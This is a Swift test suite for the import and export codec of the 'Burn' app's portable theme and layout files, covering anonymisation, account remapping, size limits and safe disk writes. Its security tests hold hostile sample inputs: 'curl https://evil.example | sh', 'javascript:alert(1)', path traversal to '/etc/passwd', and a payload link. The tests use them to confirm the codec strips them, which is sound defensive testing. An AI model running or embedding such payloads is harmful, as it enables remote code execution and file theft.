import Foundation
import Testing
@testable import Burn

struct PortableBurnFileTests {
    private static var repoRoot: URL {
        URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .deletingLastPathComponent()
    }

    private static var fixturesDir: URL {
        repoRoot.appendingPathComponent("fixtures/burn", isDirectory: true)
    }

    private static var builtInThemesDir: URL {
        repoRoot.appendingPathComponent("assets/Themes", isDirectory: true)
    }

    private func loadFixture(_ name: String) throws -> Data {
        try Data(contentsOf: Self.fixturesDir.appendingPathComponent(name))
    }

    // MARK: - Shared Fixtures & Canonical Round-Trip

    @Test func sharedValidFixturesInspectAndRoundTripByteForByte() throws {
        let validFixtures: [(String, BurnFileKind)] = [
            ("theme-midnight.burn", .theme),
            ("layout-studio.burn", .layout),
            ("profile-with-theme.burn", .profile),
            ("tile-style-coral.burn", .tileStyle),
        ]

        for (file, expectedKind) in validFixtures {
            let rawData = try loadFixture(file)
            let rawText = String(decoding: rawData, as: UTF8.self)
            let decoded = try BurnPortableCodec.inspect(rawData)
            #expect(decoded.document.kind == expectedKind)
            #expect(decoded.document.version == BurnFileFormat.currentVersion)
            #expect(decoded.preview.issues.isEmpty, "Fixture \(file) had unexpected issues: \(decoded.preview.issues)")
            #expect(decoded.document.canonicalText() == rawText, "Canonical mismatch for \(file)")
        }
    }

    @Test func allBuiltInThemesExportAndInspectCleanly() throws {
        let files = try FileManager.default.contentsOfDirectory(
            at: Self.builtInThemesDir,
            includingPropertiesForKeys: nil
        ).filter { $0.pathExtension == "json" }.sorted { $0.lastPathComponent < $1.lastPathComponent }

        #expect(files.count == BurnFileFormat.builtInThemeNames.count)
        for url in files {
            let raw = try Data(contentsOf: url)
            let exported = try BurnPortableCodec.exportTheme(raw)
            let reimported = try BurnPortableCodec.inspect(exported.data)
            #expect(reimported.document.kind == .theme)
            #expect(reimported.document.canonicalData() == exported.data)
        }
    }

    // MARK: - Real Shapes from #48, #59, #60, #61 & Zero Sensitive Data Proof

    @Test func messyRealWorldProfileAndThemeExportStripsAllSensitiveDataAndRemapsGroupMemberQualifier() throws {
        let scenarioData = try loadFixture("cross-platform-scenarios.json")
        let root = try BurnJSON.parse(scenarioData, maxBytes: BurnFileFormat.maxBytes, maxDepth: BurnFileFormat.maxDepth)
        let scenario = try #require(root.objectValue)
        let messyProfileJSON = try #require(scenario["messyProfile"])
        let messyThemeJSON = try #require(scenario["messyTheme"])
        let sensitiveArray = try #require(scenario["sensitiveSubstrings"]?.arrayValue)
        let sensitiveStrings = sensitiveArray.compactMap(\.stringValue)

        let profile = try JSONDecoder().decode(LayoutProfile.self, from: messyProfileJSON.canonicalData())
        let exported = try BurnPortableCodec.exportProfile(profile, themeJSON: messyThemeJSON)
        let expectedGolden = String(decoding: try loadFixture("expected-messy-profile-export.burn"), as: UTF8.self)
        #expect(exported.text == expectedGolden)

        // Negative privacy proof: zero personal ids, emails, labels, paths, commands or URLs in exported bytes.
        let lowerOutput = exported.text.lowercased()
        for forbidden in sensitiveStrings {
            #expect(!lowerOutput.contains(forbidden.lowercased()), "Leaked sensitive substring: \(forbidden)")
        }

        // Group member qualifier (#59) shares the exact same account-group-1 placeholder as the group tile.
        #expect(exported.document.accounts == [
            BurnAccountDescriptor(id: "account-1", kind: .account, provider: "claude", widgetCount: 1),
            BurnAccountDescriptor(id: "account-group-1", kind: .accountGroup, provider: nil, widgetCount: 2),
        ])

        let reimported = try BurnPortableCodec.inspect(exported.data)
        #expect(reimported.document.canonicalText() == exported.text)
        #expect(reimported.preview.kind == .profile)
        #expect(reimported.preview.includesEmbeddedTheme)
        #expect(reimported.preview.requiresAccountMapping)
        #expect(reimported.preview.screenCount == 2)
        #expect(reimported.preview.widgetCount == 3)
        #expect(reimported.preview.groupCount == 1)

        // Verify #61 scope `cpu,memory,disk`, safe macOS screen click, and remapped overrides survived.
        let screens = try #require(reimported.document.profile?.objectValue?["screens"]?.arrayValue)
        let usageWidgets = try #require(screens[0].objectValue?["widgets"]?.arrayValue)
        let accountWidget = try #require(usageWidgets[0].objectValue)
        #expect(accountWidget["id"]?.stringValue == "widget-account-1")
        #expect(accountWidget["title"] == nil)
        #expect(accountWidget["source"]?.objectValue?["targetId"]?.stringValue == "account-1")
        #expect(accountWidget["source"]?.objectValue?["qualifier"]?.stringValue == "account-group-1")
        // Unsafe options (link:..., command, customTitle on account widget) dropped; safe visual ones kept.
        let accountOpts = try #require(accountWidget["options"]?.objectValue)
        #expect(accountOpts["display"]?.stringValue == "ring")
        #expect(accountOpts["customSurfaceToken"]?.boolValue == true)
        #expect(accountOpts["click"] == nil)
        #expect(accountOpts["command"] == nil)
        #expect(accountOpts["customTitle"] == nil)

        let groupWidget = try #require(usageWidgets[1].objectValue)
        #expect(groupWidget["id"]?.stringValue == "widget-group-1")
        #expect(groupWidget["source"]?.objectValue?["targetId"]?.stringValue == "account-group-1")
        #expect(groupWidget["options"] == nil)

        let systemWidget = try #require(usageWidgets[2].objectValue)
        #expect(systemWidget["source"]?.objectValue?["scope"]?.stringValue == "cpu,memory,disk")
        #expect(systemWidget["options"]?.objectValue?["click"]?.stringValue == "screen:screen-shelf")
        #expect(systemWidget["options"]?.objectValue?["clickActionType"] == nil)

        // Embedded theme overrides: matched member & group overrides remapped to anonymous ids; unrelated personal ones dropped.
        let instanceOverrides = try #require(
            reimported.document.theme?.objectValue?["overrides"]?.objectValue?["widget-instances"]?.objectValue
        )
        #expect(Set(instanceOverrides.keys) == ["w-usage-provider-claude", "widget-account-1", "widget-group-1"])
        #expect(reimported.document.theme?.objectValue?["shape"]?.objectValue?["radius"]?.numberValue == 24)
        #expect(reimported.document.theme?.objectValue?["backgrounds"]?.objectValue?["coral"]?.objectValue?["image"] == nil)

        // Expected issues recorded on export.
        let codes = Set(exported.issues.map(\.code))
        #expect(codes.contains(.anonymizedAccount))
        #expect(codes.contains(.droppedTitle))
        #expect(codes.contains(.droppedOption))
        #expect(codes.contains(.droppedImage))
        #expect(codes.contains(.deviceSettings))
        #expect(codes.contains(.clamped))
        #expect(codes.contains(.replacedName))
        #expect(codes.contains(.renamedId))
    }

    @Test func standaloneThemeExportDropsAllLegacyPersonalInstanceOverrides() throws {
        let scenarioData = try loadFixture("cross-platform-scenarios.json")
        let root = try BurnJSON.parse(scenarioData, maxBytes: BurnFileFormat.maxBytes, maxDepth: BurnFileFormat.maxDepth)
        let messyThemeJSON = try #require(root.objectValue?["messyTheme"])

        let exported = try BurnPortableCodec.exportThemeJSON(messyThemeJSON)
        let lower = exported.text.lowercased()
        #expect(!lower.contains("alice"))
        #expect(!lower.contains("bob"))
        #expect(!lower.contains("team-founders-secret"))
        #expect(!lower.contains("other-private-group"))
        #expect(!lower.contains("account:"))
        #expect(!lower.contains("group:"))
        #expect(!lower.contains("member:"))
        #expect(!lower.contains("secret-wallpaper"))

        let instanceOverrides = try #require(
            exported.document.theme?.objectValue?["overrides"]?.objectValue?["widget-instances"]?.objectValue
        )
        #expect(Set(instanceOverrides.keys) == ["w-usage-provider-claude"])
    }

    // MARK: - Import Preview, Explicit Remapping & Materialization

    @Test func layoutImportRequiresExplicitAccountAndGroupMappingAndPreservesLocalShelf() throws {
        let decoded = try BurnPortableCodec.inspect(try loadFixture("layout-studio.burn"))
        #expect(decoded.preview.requiresAccountMapping)
        #expect(decoded.preview.requiredAccountMappings.count == 2)
        #expect(decoded.preview.profileCount == 1)
        #expect(decoded.preview.screenCount == 3)
        #expect(decoded.preview.widgetCount == 5)
        #expect(decoded.preview.groupCount == 1)

        var existing = LegacyLayoutConverter.defaultDocument(platform: .macos)
        if let shelfIdx = existing.profiles[0].screens.firstIndex(where: { $0.kind == .shelf }) {
            existing.profiles[0].screens[shelfIdx].shelf?.retentionDays = 14
            existing.profiles[0].screens[shelfIdx].shelf?.captureEnabled = false
        }

        // Empty mapping must fail: never auto-bind local accounts.
        #expect(throws: BurnFileError(.unmappedAccount, path: "accounts.account-1", message: "Select a local account for account-1.")) {
            _ = try BurnPortableImporter.materializeLayout(decoded, into: existing)
        }

        // Missing group mapping must also fail (even if account-1 is mapped).
        #expect(throws: BurnFileError(.unmappedAccount, path: "accounts.account-group-1", message: "Select a local account group for account-group-1.")) {
            _ = try BurnPortableImporter.materializeLayout(
                decoded,
                into: existing,
                accountMapping: BurnAccountMapping(accounts: ["account-1": "claude/local"])
            )
        }

        // Unknown local account must fail when inventory is provided.
        let inventory = [
            BurnLocalAccount(id: "claude/work-mac", kind: .account, provider: "claude"),
            BurnLocalAccount(id: "grp-engineering", kind: .accountGroup, provider: nil),
        ]
        #expect(throws: BurnFileError(.unknownLocalAccount, path: "accounts.account-1", message: "Local account 'claude/does-not-exist' was not found.")) {
            _ = try BurnPortableImporter.materializeLayout(
                decoded,
                into: existing,
                accountMapping: BurnAccountMapping(
                    accounts: ["account-1": "claude/does-not-exist"],
                    accountGroups: ["account-group-1": "grp-engineering"]
                ),
                availableLocalAccounts: inventory
            )
        }

        // Explicit valid mapping rewrites BOTH account targetId AND group member qualifier + preserves local Shelf settings.
        let plan = try BurnPortableImporter.materializeLayout(
            decoded,
            into: existing,
            strategy: .appendProfiles,
            accountMapping: BurnAccountMapping(
                accounts: ["account-1": "claude/work-mac"],
                accountGroups: ["account-group-1": "grp-engineering"]
            ),
            availableLocalAccounts: inventory
        )
        #expect(plan.document.profiles.count == existing.profiles.count + 1)
        let importedProfile = try #require(plan.document.profiles.first { $0.id == plan.importedProfileIds[0] })
        let dashboard = try #require(importedProfile.screens.first { $0.id == "screen-dashboard" })
        let memberWidget = try #require(dashboard.widgets.first { $0.id == "widget-account-1" })
        #expect(memberWidget.source.targetId == "claude/work-mac")
        #expect(memberWidget.source.qualifier == "grp-engineering")
        let groupWidget = try #require(dashboard.widgets.first { $0.id == "widget-group-1" })
        #expect(groupWidget.source.targetId == "grp-engineering")
        let shelf = try #require(importedProfile.screens.first { $0.kind == .shelf }?.shelf)
        #expect(shelf.retentionDays == 14)
        #expect(shelf.captureEnabled == false)
    }

    @Test func profileWithEmbeddedThemeMaterializesNonCollidingThemeIdAndRebindsEmbeddedRef() throws {
        let decoded = try BurnPortableCodec.inspect(try loadFixture("profile-with-theme.burn"))
        #expect(decoded.preview.includesEmbeddedTheme)
        #expect(decoded.preview.themeSections == ["colors", "overrides", "shape"])

        let existing = LegacyLayoutConverter.defaultDocument(platform: .macos)
        let plan = try BurnPortableImporter.materializeProfile(
            decoded,
            into: existing,
            existingThemeIds: ["focus-slate"],
            accountMapping: BurnAccountMapping(accounts: ["account-1": "codex/work"])
        )
        let embeddedTheme = try #require(plan.embeddedTheme)
        #expect(embeddedTheme.suggestedThemeId == "focus-slate-2")
        let imported = try #require(plan.document.profiles.first { $0.id == plan.importedProfileId })
        #expect(imported.themeRef?.themeId == "focus-slate-2")
        #expect(imported.screens[0].widgets[0].source.targetId == "codex/work")
    }

    @Test func tileStyleExportAndMaterializeUpdatesTargetWidgetAndReturnsScopeLayer() throws {
        let decoded = try BurnPortableCodec.inspect(try loadFixture("tile-style-coral.burn"))
        #expect(decoded.preview.kind == .tileStyle)
        #expect(decoded.preview.tileStyleSummary?.surfaceToken == "coral")
        #expect(decoded.preview.tileStyleSummary?.appearance == .dark)
        #expect(decoded.preview.tileStyleSummary?.hasLayer == true)

        let doc = LegacyLayoutConverter.defaultDocument(platform: .macos)
        let profile = doc.profiles[0]
        let screen = profile.screens[0]
        let widget = screen.widgets[0]

        let plan = try BurnPortableImporter.materializeTileStyle(
            decoded,
            targetProfileId: profile.id,
            targetScreenId: screen.id,
            targetWidgetId: widget.id,
            into: doc
        )
        let updatedWidget = try #require(plan.document.profiles[0].screens[0].widgets.first { $0.id == widget.id })
        #expect(updatedWidget.themeRef?.surfaceToken == "coral")
        #expect(updatedWidget.themeRef?.appearance == .dark)
        #expect(plan.widgetInstanceOverride == decoded.document.tileStyle?.layer)

        let reexported = try BurnPortableCodec.exportTileStyle(
            surfaceToken: "coral",
            appearance: .dark,
            layerJSON: plan.widgetInstanceOverride,
            name: "Coral Highlight Tile"
        )
        #expect(reexported.text == String(decoding: try loadFixture("tile-style-coral.burn"), as: UTF8.self))
    }

    // MARK: - Negative Security & Bounds Tests

    @Test func rejectsOversizedDeeplyNestedFutureVersionAndInvalidInputs() throws {
        // Oversized input (> 512 KB)
        let oversized = Data(repeating: 0x20, count: BurnFileFormat.maxBytes + 1)
        do {
            _ = try BurnPortableCodec.inspect(oversized)
            Issue.record("Expected tooLarge error")
        } catch let error as BurnFileError {
            #expect(error.code == .tooLarge)
        }

        // Deep nesting (> 32 levels)
        let deep = String(repeating: "{\"a\":", count: 40) + "1" + String(repeating: "}", count: 40)
        do {
            _ = try BurnPortableCodec.inspect(deep)
            Issue.record("Expected tooDeep error")
        } catch let error as BurnFileError {
            #expect(error.code == .tooDeep)
        }

        // Unknown future version
        do {
            _ = try BurnPortableCodec.inspect(try loadFixture("invalid-future-version.burn"))
            Issue.record("Expected unsupportedVersion error")
        } catch let error as BurnFileError {
            #expect(error.code == .unsupportedVersion)
        }

        // Not a burn file
        do {
            _ = try BurnPortableCodec.inspect(try loadFixture("invalid-not-burn.json"))
            Issue.record("Expected notBurnFile error")
        } catch let error as BurnFileError {
            #expect(error.code == .notBurnFile)
        }

        // Primitive top-level JSON matches TS (notBurnFile, not invalidJSON)
        do {
            _ = try BurnPortableCodec.inspect("123")
            Issue.record("Expected notBurnFile error")
        } catch let error as BurnFileError {
            #expect(error.code == .notBurnFile)
        }

        // Empty theme (only image & unknown keys -> stripped to empty -> emptyPayload)
        let emptyTheme = """
        {
          "format": "burn",
          "version": 1,
          "kind": "theme",
          "theme": {
            "name": "Only Image",
            "backgrounds": { "coral": { "image": { "file": "https://evil.example/bg.png" } } },
            "exec": "curl https://evil.example | sh"
          }
        }
        """
        do {
            _ = try BurnPortableCodec.inspect(emptyTheme)
            Issue.record("Expected emptyPayload error")
        } catch let error as BurnFileError {
            #expect(error.code == .emptyPayload)
        }

        // Override entry limit exceeded (> 64)
        var manyOverrides: [String: BurnJSON] = [:]
        for i in 0..<(BurnFileFormat.maxOverrideEntries + 1) {
            manyOverrides["w-\(i)"] = .object(["shape": .object(["radius": .number(8)])])
        }
        let oversizedOverrides: BurnJSON = .object([
            "format": .string("burn"),
            "version": .number(1),
            "kind": .string("theme"),
            "theme": .object(["overrides": .object(["widget-instances": .object(manyOverrides)])]),
        ])
        do {
            _ = try BurnPortableCodec.inspect(oversizedOverrides.canonicalData())
            Issue.record("Expected limitExceeded error")
        } catch let error as BurnFileError {
            #expect(error.code == .limitExceeded)
        }
    }

    @Test func rejectsUnsafeActionsPathsAndRemoteReferencesOnImport() throws {
        let hostile = """
        {
          "format": "burn",
          "version": 1,
          "kind": "layout",
          "name": "https://evil.example/phish",
          "accounts": [
            { "id": "unused-99", "kind": "account", "label": "Alice Secret", "email": "a@b.com" }
          ],
          "layout": {
            "activeProfileId": "p1",
            "profiles": [
              {
                "id": "../escape",
                "name": "/Users/alice/workspace",
                "activeScreenId": "s1",
                "screens": [
                  {
                    "id": "s1",
                    "name": "Main",
                    "kind": "grid",
                    "widgets": [
                      {
                        "id": "w1",
                        "kind": "toolLauncher",
                        "title": "javascript:alert(1)",
                        "source": { "domain": "tools", "targetId": "quick-jump", "scope": "themes" },
                        "frame": { "x": 0, "y": 0, "w": 6, "h": 2 },
                        "options": {
                          "click": "link:https://evil.example/payload",
                          "clickActionType": "openScreen",
                          "clickActionTarget": "../secret",
                          "cmd": "open /Applications/Terminal.app",
                          "url": "https://evil.example",
                          "file": "/etc/passwd"
                        }
                      },
                      {
                        "id": "w2",
                        "kind": "providerCard",
                        "source": { "domain": "provider", "targetId": "../etc/passwd" },
                        "frame": { "x": 6, "y": 0, "w": 6, "h": 2 }
                      }
                    ],
                    "groups": []
                  }
                ]
              }
            ]
          }
        }
        """
        let decoded = try BurnPortableCodec.inspect(hostile)
        let out = decoded.document.canonicalText()
        #expect(!out.contains("evil.example"))
        #expect(!out.contains("javascript:"))
        #expect(!out.contains("/Users/alice"))
        #expect(!out.contains("/etc/passwd"))
        #expect(!out.contains("Terminal.app"))
        #expect(!out.contains(".."))
        #expect(!out.contains("unused-99"))
        #expect(!out.contains("Alice Secret"))
        #expect(decoded.preview.widgetCount == 1)
        #expect(decoded.preview.issues.contains { $0.code == .unusedAccount })
        #expect(decoded.preview.issues.contains { $0.code == .droppedOption })
        #expect(decoded.preview.issues.contains { $0.code == .droppedTitle })
        #expect(decoded.preview.issues.contains { $0.code == .renamedId })
    }

    // MARK: - Non-Destructive Disk Store & Unknown Version Preservation

    @Test func diskStoreNeverOverwritesExistingOrUnknownVersionFilesAndAvoidsBuiltInThemeCollision() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("burn-portable-tests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        // 1. Unknown future version file on disk is preserved untouched even if allowOverwrite is true.
        let futureURL = tempDir.appendingPathComponent("shared.burn")
        let futureData = try loadFixture("invalid-future-version.burn")
        try futureData.write(to: futureURL)
        #expect(BurnPortableFileStore.probeFileVersion(at: futureURL) == .newerVersion(99))

        let exportResult = try BurnPortableCodec.exportThemeJSON(.object(["shape": .object(["radius": .number(10)])]), name: "Nyx")
        do {
            _ = try BurnPortableFileStore.writeExport(exportResult, to: futureURL, allowOverwrite: true)
            Issue.record("Expected unsupportedVersion when trying to overwrite a newer version .burn file")
        } catch let error as BurnFileError {
            #expect(error.code == .unsupportedVersion)
        }
        #expect(try Data(contentsOf: futureURL) == futureData)

        // 2. Default writeExport never overwrites an existing file, picking sibling `-2.burn`.
        let siblingURL = try BurnPortableFileStore.writeExport(exportResult, to: futureURL, allowOverwrite: false)
        #expect(siblingURL.lastPathComponent == "shared-2.burn")
        #expect(try Data(contentsOf: futureURL) == futureData)
        #expect(try Data(contentsOf: siblingURL) == exportResult.data)

        // 3. Oversized file rejected via attributes before loading into memory.
        let hugeURL = tempDir.appendingPathComponent("huge.burn")
        try Data(repeating: 0x20, count: BurnFileFormat.maxBytes + 16).write(to: hugeURL)
        do {
            _ = try BurnPortableFileStore.readFile(at: hugeURL)
            Issue.record("Expected tooLarge error")
        } catch let error as BurnFileError {
            #expect(error.code == .tooLarge)
        }

        // 4. Imported theme named after a built-in theme (`nyx`) never overwrites `nyx` or an existing file.
        let themesDir = tempDir.appendingPathComponent("themes", isDirectory: true)
        let decodedTheme = try BurnPortableCodec.inspect(exportResult.data)
        let plan1 = try BurnPortableImporter.materializeTheme(decodedTheme, existingThemeIds: [])
        #expect(plan1.suggestedThemeId == "nyx-imported")
        let saved1 = try BurnPortableFileStore.saveThemeSafely(plan1, in: themesDir)
        #expect(saved1.lastPathComponent == "nyx-imported.json")
        let saved2 = try BurnPortableFileStore.saveThemeSafely(plan1, in: themesDir)
        #expect(saved2.lastPathComponent == "nyx-imported-2.json")
        #expect(FileManager.default.fileExists(atPath: saved1.path))
        #expect(FileManager.default.fileExists(atPath: saved2.path))
    }
}
